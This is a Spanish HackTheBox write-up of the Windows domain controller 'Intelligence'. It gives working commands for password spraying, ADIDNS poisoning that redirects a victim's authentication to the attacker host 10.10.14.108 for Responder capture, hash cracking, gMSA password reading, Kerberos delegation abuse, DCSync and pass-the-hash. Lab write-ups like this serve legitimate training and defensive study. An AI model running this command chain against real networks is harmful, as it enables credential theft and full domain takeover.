---
icon: windows
---

# Intelligence

### Resumen

#### Detalles

| Campo                 | Detalle       |
| --------------------- | ------------- |
| **Nombre**            | Intelligence  |
| **Sistema Operativo** | Windows       |
| **Plataforma**        | HackTheBox    |
| **Fecha**             | 09/12/2026    |
| **IP Objetivo**       | 10.129.95.154 |

#### Executive Summary

La máquina **Intelligence** es un Controlador de Dominio de `intelligence.htb` que se comprometió por completo a partir de documentos PDF publicados en su web. Los documentos seguían un patrón de nombre basado en fechas, lo que permitió descargarlos todos. Uno de ellos contenía la contraseña por defecto para cuentas nuevas (`NewIntelligenceCorpUser9876`) y los metadatos del resto revelaron los nombres de usuario del dominio. Probando esa contraseña con todos los usuarios se obtuvo acceso como `Tiffany.Molina`, que aún no la había cambiado.

Con ese acceso se encontró en un recurso compartido el script `downdetector.ps1`, que el usuario `Ted.Graves` ejecutaba cada cinco minutos contra todos los registros DNS que empezaran por `web`. Como cualquier usuario del dominio podía crear registros DNS, se añadió uno que apuntaba a la máquina atacante y se capturó el hash NTLMv2 de `Ted.Graves`, que se crackeó con `rockyou.txt`.

`Ted.Graves` pertenecía al grupo `IT Support`, que podía leer la contraseña de la cuenta gMSA `svc_int$`. Esta cuenta tenía **Constrained Delegation** configurada hacia el Controlador de Dominio, lo que permitió pedir un ticket en nombre de `Administrator`, dumpear su hash y acceder como **Administrator**.

**Impacto:** compromiso total del dominio, incluyendo acceso como Administrator, debido a documentos internos expuestos públicamente, una contraseña por defecto sin cambiar, permisos de creación de registros DNS para cualquier usuario y una delegación de Kerberos demasiado permisiva.

#### Técnicas

* Information Disclosure (PDF documents)
* User Enumeration (PDF metadata)
* Password Spraying
* SMB Enumeration
* ADIDNS Poisoning (Responder)
* Password Cracking (john)
* Active Directory Enumeration (BloodHound)
* ReadGMSAPassword Abuse
* Constrained Delegation Abuse (S4U2Proxy)
* Pass-the-Ticket
* DCSync
* Pass-the-Hash

### Information Gathering

#### Port Scanning

##### TCP

Port discovering y detección de servicios y versiones

```bash
sudo nmap -sSVC -Pn -n --min-rate 5000 -p- -vv 10.129.95.154
```

| Puerto     | Servicio    | Versión                                                            |
| ---------- | ----------- | ------------------------------------------------------------------ |
| 53/tcp     | dns         | Simple DNS Plus                                                    |
| 80/tcp     | http        | Microsoft IIS httpd 10.0                                           |
| 88/tcp     | kerberos    | Microsoft Windows Kerberos                                         |
| 135/tcp    | msrpc       | Microsoft Windows RPC                                              |
| 139/tcp    | netbios     | Microsoft Windows netbios-ssn                                      |
| 389/tcp    | ldap        | Microsoft Windows Active Directory LDAP (Domain: intelligence.htb) |
| 445/tcp    | smb         |                                                                    |
| 464/tcp    | kpasswd5    |                                                                    |
| 593/tcp    | ncacn\_http | Microsoft Windows RPC over HTTP 1.0                                |
| 636/tcp    | ldaps       |                                                                    |
| 3268/tcp   | ldap        | Microsoft Windows Active Directory LDAP (Domain: intelligence.htb) |
| 3269/tcp   | ldaps       |                                                                    |
| 9389/tcp   | mc-nmf      | .NET Message Framing                                               |
| 49667+/tcp | msrpc       | Microsoft Windows RPC                                              |

El conjunto DNS + Kerberos + LDAP + SMB identifica la máquina como Controlador de Dominio de `intelligence.htb`. No están abiertos WinRM (5985) ni RDP (3389), así que no hay acceso remoto interactivo con credenciales de usuario.

#### Enumeration

##### SMB / RPC / LDAP

```bash
nxc smb 10.129.95.154
```

```
[*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:intelligence.htb) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
```

* La NULL session se acepta, pero no permite enumerar usuarios (`--users`, `--rid-brute`) ni recursos compartidos (`STATUS_ACCESS_DENIED`)
* El usuario `Guest` está deshabilitado (`STATUS_ACCOUNT_DISABLED`)
* Por RPC (`rpcclient -N`) tanto `enumdomusers` como `enumdomgroups` devuelven `NT_STATUS_ACCESS_DENIED`
* LDAP no permite consultas anónimas (`GetADUsers.py` y `GetUserSPNs.py` exigen un bind)

Sin acceso anónimo a nada del dominio, la enumeración se centra en la web.

##### Web

```bash
whatweb http://intelligence.htb
```

```
http://intelligence.htb [200 OK] Bootstrap, Email[contact@intelligence.htb], HTML5, HTTPServer[Microsoft-IIS/10.0], JQuery, Title[Intelligence]
```

La página principal ofrece dos documentos PDF para descargar.

<figure><img src="../../../.gitbook/assets/Página principal con los dos documentos descargables.png" alt="Página principal con los dos documentos descargables"><figcaption><p>Página principal con los dos documentos descargables</p></figcaption></figure>

Fuzzing de directorios

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -u http://intelligence.htb/FUZZ
```

```
documents       Status: 301
```

* El directorio `/documents` existe pero no permite listar su contenido

<figure><img src="../../../.gitbook/assets/Listado de -documents denegado.png" alt="Listado de /documents denegado"><figcaption><p>Listado de /documents denegado</p></figcaption></figure>

* Los documentos se nombran con la fecha de subida (`2020-01-01-upload.pdf`, `2020-12-15-upload.pdf`) y su contenido es texto de relleno en latín

<figure><img src="../../../.gitbook/assets/Uno de los PDF descargables, con texto de relleno.png" alt="Uno de los PDF descargables, con texto de relleno"><figcaption><p>Uno de los PDF descargables, con texto de relleno</p></figcaption></figure>

Como el nombre de los documentos es predecible, se desarrolló un script que prueba todas las fechas entre 2018 y 2026 y muestra los PDF que existen.

```python
import requests
from datetime import date
from concurrent.futures import ThreadPoolExecutor, as_completed

def check_file(file):
    try:
        req = requests.get(f"http://intelligence.htb/documents/{file}")
        if req.status_code == 200:
            return file, req.headers.get("Content-Length", "Unknown")
    except requests.RequestException:
        pass
    return None

with ThreadPoolExecutor(max_workers=20) as executor:
    futures = []
    for year in range(2018, 2027):
        for month in range(1, 13):
            for day in range(1, 32):
                try:
                    date(year, month, day)
                except ValueError:
                    continue
                futures.append(executor.submit(check_file, f"{year}-{month:02d}-{day:02d}-upload.pdf"))
    for future in as_completed(futures):
        if (result := future.result()):
            print(result)
```

```bash
python3 fuzzing_pdfs.py
```

```
('2020-01-01-upload.pdf', '26835')
('2020-01-02-upload.pdf', '27002')
...
('2021-03-25-upload.pdf', '27327')
```

**Resultado:** Se descubren 99 documentos, entre enero de 2020 y marzo de 2021.

**Búsqueda de información en los documentos**

Para no revisarlos uno a uno, se modificó el script para extraer el texto de cada PDF con `pypdf` y mostrar solo los que contienen palabras clave.

```python
import requests, io
from pypdf import PdfReader
# ... mismo bucle de fechas que el script anterior ...

keywords = ["user", "password", "access", "host", "credentials", "database", "secret", "admin", "account", "guide", "intelligence", "corp"]

for future in as_completed(futures):
    if (result := future.result()):
        file_name, content = result
        reader = PdfReader(io.BytesIO(content))
        text = '\n'.join(page.extract_text() or "" for page in reader.pages)
        if any(word in text.lower() for word in keywords):
            print(f"{file_name} puede ser relevante")
```

```bash
python3 fuzzing_pdfs.py
```

```
2020-06-04-upload.pdf puede ser relevante
2020-12-30-upload.pdf puede ser relevante
```

* `2020-06-04-upload.pdf` es una guía para cuentas nuevas con la contraseña por defecto `NewIntelligenceCorpUser9876`

<figure><img src="../../../.gitbook/assets/Guía de cuentas nuevas con la contraseña por defecto.png" alt="Guía de cuentas nuevas con la contraseña por defecto"><figcaption><p>Guía de cuentas nuevas con la contraseña por defecto</p></figcaption></figure>

* `2020-12-30-upload.pdf` es un aviso interno: tras unas caídas de los servidores web, **Ted** ha puesto un script para avisar si vuelve a pasar, y se están restringiendo las cuentas de servicio

<figure><img src="../../../.gitbook/assets/Aviso interno que menciona el script de Ted.png" alt="Aviso interno que menciona el script de Ted"><figcaption><p>Aviso interno que menciona el script de Ted</p></figcaption></figure>

**Usuarios en los metadatos**

Se tenía una contraseña pero ningún nombre de usuario. Los metadatos de los PDF revelaron el autor de cada documento.

```bash
wget http://intelligence.htb/documents/2020-06-04-upload.pdf
exiftool 2020-06-04-upload.pdf
```

```
Creator                         : Jason.Patterson
```

```bash
kerbrute -user Jason.Patterson -domain intelligence.htb
```

```
[*] Valid user => Jason.Patterson
```

El autor es un usuario válido del dominio, así que se adaptó el script para sacar el campo `Creator` de todos los documentos.

```python
for future in as_completed(futures):
    if (result := future.result()):
        file_name, content = result
        reader = PdfReader(io.BytesIO(content))
        try:
            print(f"{file_name} --- {reader.metadata.creator}")
        except:
            print(file_name)
```

```bash
python3 fuzzing_pdfs.py
```

```
2020-01-01-upload.pdf --- William.Lee
2020-01-02-upload.pdf --- Scott.Scott
2020-01-04-upload.pdf --- Jason.Wright
...
2021-03-25-upload.pdf --- Ian.Duncan
```

Se guardaron los nombres en `users.txt` y se eliminaron los duplicados.

```bash
remove-duplicates users.txt
```

**Usuarios enumerados**: 30 usuarios únicos, entre ellos `Jason.Patterson`, `Tiffany.Molina`, `William.Lee`, `Jose.Williams` y `Ian.Duncan`.

### Explotación

#### Foothold

* **Vulnerabilidad:** Information Disclosure (contraseña por defecto en un documento público) + Password Spraying
* **Exploit:** `nxc`, `smbclient`
* **Procedimiento:**

1. **Password Spraying con la contraseña por defecto**: se prueba `NewIntelligenceCorpUser9876` con todos los usuarios obtenidos de los metadatos.

```bash
nxc smb 10.129.95.154 -u users.txt -p 'NewIntelligenceCorpUser9876' --continue-on-success
```

<figure><img src="../../../.gitbook/assets/La contraseña por defecto es válida para Tiffany.Molina.png" alt="La contraseña por defecto es válida para Tiffany.Molina"><figcaption><p>La contraseña por defecto es válida para Tiffany.Molina</p></figcaption></figure>

_Credenciales obtenidas:_ `Tiffany.Molina:NewIntelligenceCorpUser9876`

2. **Enumeración de recursos compartidos**: sin WinRM ni RDP, el acceso se hace por SMB.

```bash
nxc smb 10.129.95.154 -u 'Tiffany.Molina' -p 'NewIntelligenceCorpUser9876' --shares
```

```
IPC$      READ
IT        READ
NETLOGON  READ
SYSVOL    READ
Users     READ
```

3. **Lectura de la flag desde el recurso `Users`**:

```bash
smbclient -U 'Tiffany.Molina%NewIntelligenceCorpUser9876' //10.129.95.154/Users
```

* **Evidencia:** (`user.txt`)

<figure><img src="../../../.gitbook/assets/Descarga de user.txt desde el escritorio de Tiffany.Molina.png" alt="Descarga de user.txt desde el escritorio de Tiffany.Molina"><figcaption><p>Descarga de user.txt desde el escritorio de Tiffany.Molina</p></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Contenido de user.txt.png" alt="Contenido de user.txt"><figcaption><p>Contenido de user.txt</p></figcaption></figure>

#### Privesc

Con credenciales válidas ya es posible enumerar el dominio. Se obtuvo la lista completa de usuarios (41 cuentas, con `--users`) y en el recurso `IT` se encontró el script mencionado en el aviso interno.

* **Vulnerabilidades:** ADIDNS Poisoning (cualquier usuario puede crear registros DNS) + Password Cracking > ReadGMSAPassword Abuse > Constrained Delegation Abuse (S4U2Proxy hacia `WWW/dc.intelligence.htb`)
* **Exploit:** `bloodyAD`, `Responder`, `john`, `rusthound-ce`, `nxc`, `getST.py`, `secretsdump.py`, `smbclient`
* **Procedimiento:**

1. **Análisis del script `downdetector.ps1`**: se descarga del recurso `IT`.

```bash
smbclient -U 'Tiffany.Molina%NewIntelligenceCorpUser9876' //10.129.95.154/IT
```

```
smb: \> get downdetector.ps1
```

<figure><img src="../../../.gitbook/assets/Script downdetector.ps1 de Ted.Graves.png" alt="Script downdetector.ps1 de Ted.Graves"><figcaption><p>Script downdetector.ps1 de Ted.Graves</p></figcaption></figure>

El script se ejecuta cada cinco minutos, recorre los registros DNS del dominio cuyo nombre empieza por `web` y les hace una petición HTTP con `-UseDefaultCredentials`. Es decir, se autentica con las credenciales de quien lo ejecuta (`Ted.Graves`) contra cualquier host que coincida.

2. **Comprobación de permisos sobre la zona DNS**:

```bash
bloodyAD --host 10.129.95.154 -d intelligence.htb -u Tiffany.Molina -p 'NewIntelligenceCorpUser9876' get writable
```

```
distinguishedName: DC=intelligence.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=intelligence,DC=htb
permission: CREATE_CHILD
```

Se obtuvo que el usuario puede crear registros en la zona `intelligence.htb`.

3. **ADIDNS Poisoning**: se crea el registro `web` apuntando a la máquina atacante y se deja **Responder** escuchando.

```bash
bloodyAD --host 10.129.95.154 -d intelligence.htb -u 'Tiffany.Molina' -p 'NewIntelligenceCorpUser9876' add dnsRecord web 10.10.14.108
```

Cuando se ejecuta la tarea programada, el script hace la petición al nuevo registro y Responder captura la autenticación.

<figure><img src="../../../.gitbook/assets/Responder captura el hash NTLMv2 de Ted.Graves.png" alt="Responder captura el hash NTLMv2 de Ted.Graves"><figcaption><p>Responder captura el hash NTLMv2 de Ted.Graves</p></figcaption></figure>

Se obtuvo el hash NTLMv2 de `Ted.Graves`.

4. **Se crackea el hash obtenido con el diccionario `rockyou.txt`**:

```bash
john Ted.Graves_NTLMv2.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

```
Mr.Teddy         (Ted.Graves)
```

_Credenciales obtenidas:_ `Ted.Graves:Mr.Teddy`

5. **Enumeración del dominio con BloodHound**:

```bash
rusthound-ce -d intelligence.htb -f dc.intelligence.htb -i 10.129.95.154 -u 'Ted.Graves' -p 'Mr.Teddy' -z -c All
```

`Ted.Graves` es miembro de `IT Support`, que tiene `ReadGMSAPassword` sobre la cuenta gMSA `svc_int$`.

<figure><img src="../../../.gitbook/assets/Ted.Graves  MemberOf IT Support  ReadGMSAPassword sobre SVC_INT$.png" alt="Ted.Graves > MemberOf IT Support > ReadGMSAPassword sobre SVC_INT$"><figcaption><p>Ted.Graves > MemberOf IT Support > ReadGMSAPassword sobre SVC_INT$</p></figcaption></figure>

6. **ReadGMSAPassword Abuse**: se lee la contraseña gestionada de `svc_int$`.

```bash
nxc ldap 10.129.95.154 -u 'Ted.Graves' -p 'Mr.Teddy' --gmsa
```

<figure><img src="../../../.gitbook/assets/Hash NTLM de svc_int$ obtenido con --gmsa.png" alt="Hash NTLM de svc_int$ obtenido con --gmsa"><figcaption><p>Hash NTLM de svc_int$ obtenido con --gmsa</p></figcaption></figure>

Se obtuvo el hash NTLM de `svc_int$`: `be1e46cf2b5aab1403149cc21e3c9260`

7. **Constrained Delegation Abuse**: según BloodHound, `svc_int$` tiene `AllowedToDelegate` sobre el Controlador de Dominio. Con su hash se pide un ticket de servicio en nombre de `Administrator` (S4U2self + S4U2Proxy).

<figure><img src="../../../.gitbook/assets/SVC_INT$ con AllowedToDelegate sobre DC.INTELLIGENCE.HTB.png" alt="SVC_INT$ con AllowedToDelegate sobre DC.INTELLIGENCE.HTB"><figcaption><p>SVC_INT$ con AllowedToDelegate sobre DC.INTELLIGENCE.HTB</p></figcaption></figure>

```bash
getST.py 'intelligence.htb/svc_int' -hashes ':be1e46cf2b5aab1403149cc21e3c9260' -impersonate 'Administrator' -spn "WWW/dc.intelligence.htb"
export KRB5CCNAME=Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache
nxc smb 10.129.95.154 --use-kcache
```

```
[*] Saving ticket in Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache
[+] intelligence.htb\Administrator from ccache (Pwn3d!)
```

Se obtuvo un ticket válido como `Administrator`.

8. **DCSync**: con el ticket se dumpea el hash de `Administrator`.

```bash
secretsdump.py -k -no-pass -just-dc-user Administrator intelligence.htb/Administrator@dc.intelligence.htb
```

```
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9075113fe16cf74f7c0f9b27e882dad3:::
```

Se obtuvo el hash NTLM de `Administrator`: `9075113fe16cf74f7c0f9b27e882dad3`

9. **Pass-the-Hash**: se accede al recurso `Users` como `Administrator`.

```bash
smbclient //10.129.95.154/Users -U Administrator --pw-nt-hash 9075113fe16cf74f7c0f9b27e882dad3
```

* **Evidencia:** (`root.txt`)

<figure><img src="../../../.gitbook/assets/Descarga de root.txt desde el escritorio de Administrator.png" alt="Descarga de root.txt desde el escritorio de Administrator"><figcaption><p>Descarga de root.txt desde el escritorio de Administrator</p></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Contenido de root.txt.png" alt="Contenido de root.txt"><figcaption><p>Contenido de root.txt</p></figcaption></figure>

#### Notes

* Para Kerberos hace falta sincronizar el reloj con el DC: `sudo rdate -ns 10.129.95.154`
* Hay que añadir `intelligence.htb` y `dc.intelligence.htb` al `/etc/hosts`
* La tarea de `downdetector.ps1` se ejecuta cada cinco minutos, así que puede tardar en llegar el hash a Responder
